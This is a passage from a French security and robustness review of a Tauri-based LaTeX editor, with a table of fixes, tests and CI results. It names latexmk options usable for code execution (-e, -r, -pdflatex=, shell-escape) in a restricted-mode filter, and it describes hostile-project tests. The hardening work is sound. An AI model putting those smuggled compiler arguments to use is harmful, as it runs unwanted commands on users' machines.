Bilan : 42 critères examinés : 29 PASS, 9 PARTIAL, 4 FAIL (TRM-06, PDF-09, FS-11 sous Windows, PRJ-06).

## 6. Sécurité et robustesse : autres points examinés

- **Capacités Tauri** : pas de plugin `fs` ni `shell` exposé au webview (`tauri-plugin-fs` n'est tiré que par `dialog`, sans permission accordée) ; toutes les opérations fichiers passent par les commandes `fs_*` du cœur, qui valident les chemins. Le terminal est exposé par `pty_spawn`, limité aux profils résolus par le cœur, **sauf** les arguments (B-1). Les commandes Tauri de l'application ne sont pas filtrées par l'ACL (comportement normal de Tauri 2 pour les commandes de l'application) : tout script du webview peut les appeler, ce qui rend la CSP et l'absence d'injection HTML essentielles.
- **Injection HTML** : `markdown-it` en `html: false` (`src/assistant/markdown.ts:63`), liens interceptés et confirmés (`src/assistant/Transcript.tsx:23`, `src/util/links.ts:6-10`, schémas `http(s)` seuls). Les `innerHTML` restants sont statiques ou issus de jetons internes.
- **Traversée de chemins** : `parse_rel` refuse `..`, absolus et `:` ; `resolve_in` canonicalise l'ancêtre existant (liens symboliques et jonctions). Fenêtre TOCTOU entre canonicalisation et écriture (substitution de lien), acceptable pour un outil local. Noms réservés Windows (`CON`, `NUL`) non refusés : sans gravité.
- **Commandes** : arguments toujours séparés, jamais de shell pour la compilation ; échappement `cmd` correct pour les `.bat` ; magic `program` sans effet sur la ligne de commande.
- **Nettoyage des processus** : Job Object (compilation), groupe de processus (Unix), `kill_on_drop`, `shutdown()` sur `RunEvent::Exit` (`state.rs:190-197`) ; `ollama serve` volontairement détaché.
- **Mémoire** : tampon PTY 256 Kio, console 8 Mio, journal 8 Mio (`compile/service.rs:83, 453`), journal en direct 2 Mo côté frontend (`src/state/compile.ts:50, 88-89`), cache Markdown 2 000 entrées, transcription virtualisée à 200 tours. Points ouverts : M-2, M-3. La file `mpsc` entre lecture PTY et coalescence est non bornée, mais vidée en continu.
- **Paniques sur les chemins IPC** : `unwrap` restants hors tests uniquement après vérification de type (`settings/schema.rs:343, 370-372`), sur des expressions régulières constantes, ou au démarrage (`app.rs:152`). Rien de dangereux.
- **UTF-8** : `Utf8Carry`, `NdjsonReader` à octets et `split_backlog` corrects et testés à toutes les positions de coupure ; journaux en `lossy` (M-4).

## 7. Licences

- **Déclaration** : GPL-3.0-or-later dans `Cargo.toml`, `package.json`, en-têtes SPDX ; `LICENSE` absent (B-3).
- **Cargo (graphe Windows, dépendances normales)** : MIT, Apache-2.0, ISC, BSD, Zlib, Unicode-3.0, BSL-1.0, CC0, Unlicense, 0BSD : compatibles. MPL-2.0 (`cssparser`, `selectors`, `dtoa-short`, `option-ext`, via Tauri/wry) : copyleft faible au fichier, compatible GPL-3 (section 3.3 de la MPL), à citer. `aws-lc-sys` (ISC, Apache-2.0, MIT, BSD-3) : compatible, le code d'origine OpenSSL est relicencié. **Aucune dépendance AGPL, SSPL, commerciale ou inconnue.**
- **npm (production)** : MIT (45), OFL-1.1 (3 polices IBM Plex), Apache-2.0, ISC, BSD-2-Clause, Python-2.0 (`argparse`, via `markdown-it` : compatible GPL). Aucune incompatibilité. Les dépendances de développement (dont `@napi-rs/canvas`, `playwright-core`) ne sont pas distribuées.
- **Polices** : 30 fichiers `woff`/`woff2` IBM Plex dans `dist/assets/` ; l'OFL-1.1 autorise l'embarquement mais impose de livrer la licence et l'avis de copyright, absents (B-3). Ne pas renommer les polices modifiées (« Reserved Font Name » : sans objet ici tant qu'elles ne sont pas modifiées).
- **`deny.toml`** : voir M-11 ; `cargo deny` et `cargo about` jamais exécutés.

## 8. Ce qui est bien fait

- Contrat IPC unique côté Rust, vérifié contre `types.ts` par `tsc` (60 exemples, 64 commandes, 21 événements, 68 clés de réglages).
- Parseur de journal, SyncTeX et détection de racine en crates pures, avec fixtures réelles, fuzz et mesures.
- Écriture atomique conditionnelle par hash, auto-écritures distinguées des écritures externes, watcher regroupé, une seule compilation pour une rafale d'agent.
- Gestion de l'UTF-8 coupé sur les trois chemins (PTY, PTY rattaché, NDJSON) avec tests exhaustifs.
- Rapports d'intégration honnêtes sur ce qui n'a pas pu être vérifié ; chiffres annoncés exacts.

## 9. Ordre de traitement recommandé

1. B-1, B-2, I-3 (modèle de confiance), avec tests d'intégration « projet hostile ».
2. I-1 (portées opener) et I-5 (rattrapage de l'import xterm).
3. CI Windows (I-8) : `cargo check`, `clippy`, tests ; corriger I-7, puis I-2 et I-4 sur machine Windows.
4. B-3 (licences) avant la première construction d'installeur diffusée ; I-6 et les points de `BUILD_WINDOWS.md` (4.3).
5. Mineurs au fil de l'eau.

## 10. Corrections suite à la revue

Date : 8 novembre 2026. Tous les points Bloquant et Important ont été traités ; les points Mineurs sont laissés en l'état sauf M-10, M-11 et M-13, corrigés en passant parce qu'ils touchaient directement une correction. Chaque correction vise la cause et s'accompagne d'un test de non-régression quand c'est faisable.

### 10.1 État par constat

| ID | État | Correction | Test |
|---|---|---|---|
| B-1 | corrigé | Cœur : `pty_spawn` n'accepte un `argsOverride` que s'il est identique aux `args` du profil ou d'une entrée de son sous-menu, résolus par le cœur (profils intégrés et `terminal.profiles`, réglage utilisateur uniquement) ; sinon erreur `restricted` (`ipc/commands/pty.rs`, `checked_args`). Frontend : `workspace.json` n'enregistre plus que `profileId` et l'index de sous-menu ; à la lecture, les arguments éventuels sont ignorés, seuls les profils connus et disponibles sont retenus, et le panneau propose « Rouvrir les terminaux » au lieu de lancer quoi que ce soit (`src/terminal/restore.ts`, `TerminalPanel.tsx`). | `tests/hostile_project.rs` (`hostile_workspace_cannot_spawn_commands`), Vitest `terminal-restore.test.ts`, E2E `tests/e2e/smoke-real.mjs` (11/11 contre l'application réelle Linux) |
| B-2 | corrigé | `compile.extraArgs`, `compile.shellEscape` et `compile.compileOnOpen` de portée projet ne s'appliquent que si le dossier est `trusted` (`SettingsStore::project_trusted`, synchronisé par le cœur à l'ouverture et à `project_set_trust`) ; `settings_set` refuse de les écrire en portée projet hors confiance. Nouvelle raison `TrustReason::ProjectSettings`, détectée aussi quand le watcher voit apparaître ces clés en cours de session. En mode restreint, `compile.extraArgs` est en plus filtré par liste blanche (`-silent`, `-interaction=…`, `-halt-on-error`…) : `-e`, `-r`, `-pdflatex=`, `-*shell-escape`, `-Z`, arguments positionnels, etc. sont écartés avec une notification. Une compilation `trigger = open` est refusée par le cœur si `compileOnOpen` n'est pas effectif. | `settings/store.rs` (`sensitive_project_keys_need_trust`), `compile/recipes.rs` (`restricted_extra_args`), `project/trust.rs`, `tests/hostile_project.rs` (dont un témoin avec le vrai latexmk : l'attaque s'exécute dans un dossier approuvé, pas en mode restreint) |
| B-3 | corrigé | `LICENSE` : texte officiel GPL-3.0 (copie de `/usr/share/common-licenses/GPL-3`, paquet Debian `base-files`). `scripts/gen-notices.mjs` (`npm run notices`) génère `THIRD_PARTY_NOTICES.md` depuis `cargo metadata` (cible `x86_64-pc-windows-msvc`, dépendances normales : 341 crates) et les dépendances de production de `package-lock.json` (44 paquets), avec les textes lus dans les paquets ; avis « Copyright 2017 IBM Corp. » et OFL-1.1 complète des polices IBM Plex en tête. Copies dans `src-tauri/resources/licenses/`, listées explicitement dans `bundle.resources` (une absence fait échouer `tauri build`) ; `bundle.licenseFile` pour la page NSIS ; Aide > À propos renvoie au dossier `licenses`. `deny.toml` : clarification fausse de `ring` supprimée, graphe Windows et Linux ; `cargo deny check licenses` : `licenses ok`. | `tests/tauri_config.rs` (`licenses_are_bundled`), `node scripts/gen-notices.mjs --check` en CI |
| I-1 | corrigé | `opener:allow-open-url` avec portée `https://*` et `http://*` (plus de `allow-open-path`). « Ouvrir dans la visionneuse externe » passe par une nouvelle commande cœur `pdf_open_external` (65e commande) qui ouvre le dernier PDF compilé du projet : le webview ne fournit aucun chemin. | `tests/tauri_config.rs` (`opener_urls_are_scoped`), contrat IPC (65 commandes, Rust et Vitest) |
| I-2 | corrigé | `resolve_in` canonicalise racine et cible par `std::fs::canonicalize` puis retire `\\?\` et `\\?\UNC\` à la main quelle que soit la longueur ; `display_abs` et `to_rel` utilisent le même retrait. Pour les appels Win32 directs (`ReplaceFileW`), la forme verbatim est remise (`to_verbatim`). | `files/paths.rs` : `verbatim_prefix_stripped_at_any_length` (toutes plateformes), `long_paths_stay_inside_and_display_without_prefix` (`cfg(windows)`, chemin de plus de 300 caractères, lecture et écriture atomique) |
| I-3 | corrigé | Racine commençant par `-` passée en `./<racine>` à latexmk, aux moteurs et à `latexmk -c` (`recipes::root_arg`). | `compile/recipes.rs` (`root_named_like_an_option`), `tests/hostile_project.rs` (`root_file_named_like_an_option`) |
| I-4 | corrigé (à confirmer sous Windows) | portable-pty échappe chaque argument et n'a pas de `raw_arg` : la ligne, échappée comme pour la compilation (`quote_cmd_arg`), est transmise par la variable `CARTOUCHE_CMD_LINE` et lancée par `cmd.exe /d /s /c %CARTOUCHE_CMD_LINE%` ; aucun argument de `cmd.exe` ne contient d'espace ni de guillemet. | `proc/spawn.rs` (`cmd_via_env_line`, chemin « Jean Dupont ») ; lancement ConPTY réel de `claude.cmd` à vérifier sous Windows |
| I-5 | corrigé | Réécriture par arbre syntaxique (acorn) au lieu d'une expression régulière : couvre `a.b.toString=`, `o["toString"]=`, `Object.assign(o, {toString})`, ne touche ni chaînes ni commentaires, idempotente. Contrôle d'exécution réel `scripts/check-frozen.mjs` (lancé par `npm run build`) : chaque chunk est importé dans Chromium sous `Object.prototype` gelé et comparé à un import normal ; témoin vérifié (sans le plugin, `XtermHost` et `addon-webgl` échouent avec l'erreur de l'intégration). `xtermHost()` notifie l'échec et ne mémorise plus la promesse rejetée. `freezePrototype` est conservé : le contrôle d'exécution en rend le coût acceptable. | Vitest `freeze-prototype.test.ts` (7 cas), `xterm-import.test.ts` (échoue sans la correction), `check-frozen.mjs` |
| I-6 | corrigé | `cross-env` pour `dev:mock` et `build:mock` ; script `e2e` vers un fichier absent retiré. | job `windows` de la CI (`npm run build:mock`) |
| I-7 | corrigé, vérifié sous Windows (10.5) | `pty_smoke` : `/c chcp 65001 >NUL & echo é€ %CARTOUCHE_ROOT%`. Les tests ne passent plus par `argsOverride` (refusé depuis B-1) mais remplacent les arguments dans `SpawnParams`. Compilation du code `cfg(windows)` confiée à la CI. | `tests/pty_smoke.rs`, job `windows` |
| I-8 | corrigé | `.github/workflows/ci.yml` : ubuntu-latest (fmt, clippy, tests avec TeX réel, `cargo deny`, avis à jour, tsc, ESLint, Vitest, build, fumée) et windows-latest (`cargo check`/`clippy`/`test`, tsc, Vitest, build, build:mock, installeur NSIS et sa taille). `.github/workflows/e2e-windows.yml` (manuel) : application réelle sous WebView2 par tauri-driver et msedgedriver. | workflows ; `tests/e2e/smoke-real.mjs` exécuté localement contre l'application réelle Linux |
| M-10 | corrigé | `smoke-mock.mjs` démarre lui-même `vite preview` et trouve Chrome, Chromium ou Edge (`scripts/browser.mjs`). | exécution : 33 vérifications, 0 échec |
| M-11 | corrigé | Voir B-3. | `cargo deny check licenses` |
| M-13 | partiel | Renvois « §7 » corrigés en « §8 » ; `aws-lc-sys` et Defender ajoutés au guide (voir 4.3). | relecture |
| M-1 | corrigé (9 nov.) | `keybindings_import` et `keybindings_export` ne reçoivent plus de chemin : le cœur ouvre lui-même le dialogue natif (`tauri-plugin-dialog`, filtre JSON, confirmation d'écrasement par le dialogue d'enregistrement) et refuse tout fichier sans extension `.json`. Réponses : `KeybindingsFile \| null` et `AbsPath \| null` (`null` = annulé). | `settings.rs` (`keybindings_file_must_be_json`), Vitest (commandes envoyées sans argument) ; dialogue à vérifier à la main |
| M-2 | corrigé (9 nov.) | `fitHistory` (`src/assistant/prompts.ts`) : les échanges les plus anciens (question et réponses, jamais séparées) sont retirés pour tenir dans `ai.numCtx` moins la réserve de réponse, le prompt système et le dernier message ; note « N messages anciens non envoyés au modèle » sur le tour. Estimation `estimateTokens` (caractères / 3,5) : approximative. | Vitest, 4 cas |
| M-3 | corrigé (9 nov.) | Ligne de sortie des moteurs bornée à 1 Mio (`LINE_MAX`, émise par morceaux sans couper un caractère) ; ligne NDJSON bornée à 4 Mio (la dernière ligne de `/api/generate` porte `context`, environ 1 Mio à 128k jetons), écartée au-delà. | `runner.rs` (`splitter_caps_long_lines`), `client.rs` (`ndjson_oversized_line_dropped`) |
| M-4 | corrigé (9 nov.) | Journaux et sortie des moteurs décodés ligne par ligne : UTF-8 strict, sinon Windows-1252 (`decode_tool_line`, `decode_tool_output`, `LineSplitter`). La console reste affichée en direct, ligne inachevée comprise (progression « [1] [2] »). Limite : une ligne CP1252 dont le seul octet non ASCII est en toute fin reste lue en UTF-8. | `textfile.rs`, `runner.rs` (4 tests du découpage), `diagnostics.rs` (`cp1252_log_keeps_accented_path`) |
| M-9 | corrigé (9 nov.) | CSP complétée : `base-uri 'none'; form-action 'none'; frame-ancestors 'none'; object-src 'none'` ; `tauri.windows.conf.json` n'en définit pas d'autre. | `tauri_config.rs` (`csp_closes_non_fetch_directives`) |
| M-12 | corrigé (9 nov.) | `.gitattributes` racine : `* text=auto eol=lf` ; les fixtures gardent `* -text`. | `git ls-files --eol` |
| M-5 à M-8 | non corrigé | Hors périmètre. | |

### 10.2 Demande de modification du contrat (8.4)

Deux évolutions rétrocompatibles côté réponses, à consigner dans `docs/ipc.md` et l'annexe D lors de la prochaine PR « contrat » (pas d'incrément de `ipcVersion` appliqué ici) :

1. `TrustReason` gagne la valeur `projectSettings` (`src-tauri/src/ipc/types.rs`, `src/ipc/types.ts`) ; `pty_spawn` peut renvoyer `restricted` quand `argsOverride` ne correspond à aucune entrée de sous-menu ; `settings_set` en portée projet renvoie `invalidArgument` pour les clés sensibles hors confiance ; `compile_start` avec `trigger = open` renvoie `restricted` si la compilation à l'ouverture n'est pas effective.
2. Nouvelle commande 65 `pdf_open_external` (sans argument, `void`, erreurs `noProject`, `notFound`, `spawnFailed`).
3. Section 3.6 de la spec : « clés autorisées au niveau projet : `compile.*` » doit préciser que `compile.extraArgs`, `compile.shellEscape` et `compile.compileOnOpen` ne s'appliquent qu'aux dossiers approuvés.
4. (M-1, 9 novembre) `keybindings_import` et `keybindings_export` ne prennent plus d'argument (`PathReq` retiré) ; ils renvoient respectivement `KeybindingsFile | null` et `AbsPath | null`, `null` signifiant que l'utilisateur a annulé le dialogue. Changement incompatible pour un client qui envoyait un chemin.

### 10.3 Vérifications relancées (Linux x86_64, Rust 1.97, Node 22.23)

| Commande | Résultat |
|---|---|
| `cargo fmt --all --check` | propre |
| `cargo test --workspace` | 197 réussis, 0 échec, 5 ignorés (184 avant ; +13 : `hostile_project` 5, `tauri_config` +2, unitaires +6) |
| `cargo test --workspace -- --include-ignored --skip perf_` | 0 échec (tests TeX Live réels compris) |
| `cargo clippy --workspace --all-targets -- -D warnings` | propre |
| `cargo deny check licenses` | `licenses ok` |
| `npx tsc --noEmit` | propre |
| `npx vitest run` | 9 fichiers, 78 tests réussis (70 avant) |
| `npm run lint` | propre |
| `npm run build` | 236,3 Ko gzip (budget 250 Ko), montage paresseux vérifié, 36 chunks importés sous prototype gelé, 0 échec |
| `npm run build:mock` puis `node scripts/smoke-mock.mjs` | 33 vérifications, 0 échec |
| `node scripts/gen-notices.mjs --check` | à jour |
| E2E réel (`scripts/wd-real.mjs tests/e2e/smoke-real.mjs`, WebKitGTK, projet hostile) | 11 vérifications, 0 échec |

### 10.4 Reste à vérifier sous Windows

Vérifié le 9 novembre sur un PC Windows (voir 10.5) : compilation et `clippy -D warnings` du code `cfg(windows)` ; `pty_smoke` sous ConPTY avec `chcp 65001` ; chemins de plus de 260 caractères et `ReplaceFileW` ; compilations réelles avec MiKTeX.

Reste à confirmer : le lancement réel d'un profil `.cmd` (Claude Code installé par npm) depuis un compte dont le nom contient une espace (I-4) ; dans l'application, l'ouverture d'URL et de PDF externes, le dialogue natif des raccourcis (M-1), la note « messages anciens » de l'assistant (M-2) et la console en direct pendant une compilation ; la page de licence NSIS et le dossier `licenses` après installation ; le premier passage du job `windows` de la CI ; le workflow E2E Windows (version de msedgedriver alignée sur WebView2).

### 10.5 Vérification sous Windows (9 novembre 2026)

Windows 11 26200, Rust 1.97 MSVC, Visual Studio 2022, MiKTeX, Node 25.9. Première exécution réelle du code `cfg(windows)`. Elle a révélé cinq défauts propres à Windows, tous corrigés :

| Défaut | Cause | Correction |
|---|---|---|
| Vitest : `terminal-restore.test.ts` ne se charge pas | module virtuel `@solid-refresh` transformé en URL `file:///@solid-refresh` invalide | `solid({ hot: false })` dans `vitest.config.ts` |
| `clippy -D warnings` échoue | `Collect` (aide des tests Unix) jamais construit sous Windows | `#[cfg(unix)]` |
| `ReplaceFileW` : erreur 123 | la forme `\\?\` ne convertit plus `/` en `\` | `to_verbatim_str` normalise les séparateurs |
| Terminal figé après `exit` | sous ConPTY, la fin de l'enfant ne ferme pas le tube de sortie tant que le pseudo-console existe ; `pty:exit` jamais émis | un fil attend le processus puis libère le master (`ClosePseudoConsole`) ; le test répond à `ESC[6n` comme xterm.js |
| BibTeX : « I couldn't open database file » | Perl MSYS de Git : latexmk met des chemins `/c/...` dans `BIBINPUTS`, illisibles par BibTeX natif | Perl MSYS ou Cygwin écarté sous Windows ; repli sur tlperl, sinon recette directe |

| Commande | Résultat |
|---|---|
| `scripts/build.sh --debug` | build réel en 6 min 33 s, 0 erreur, 0 avertissement ; l'application démarre |
| `cargo fmt --all --check` | propre |
| `cargo clippy --workspace --all-targets -- -D warnings` | propre |
| `cargo test --workspace --no-fail-fast -- --include-ignored --skip perf_` | 0 échec (cœur : 116 tests unitaires ; compilations réelles MiKTeX : 3/3) |
| `npx tsc --noEmit`, `npm run lint` | propres |
| `npx vitest run` | 9 fichiers, 83 tests réussis |
| `npm run build` / `npm run build:mock` | 237,0 Ko gzip (budget 250 Ko), 36 chunks sous prototype gelé, 0 échec |
| `scripts/build.sh --mock` puis `smoke-mock.mjs` | fumée : tout est vert |

Remarques : sur ce poste, aucun Perl Windows natif n'est installé ; Cartouche y utilise donc la recette directe (latexmk sous MiKTeX demande Strawberry Perl). Le nom du compte ne contient pas d'espace, I-4 n'a donc pas pu être vérifié en conditions réelles.
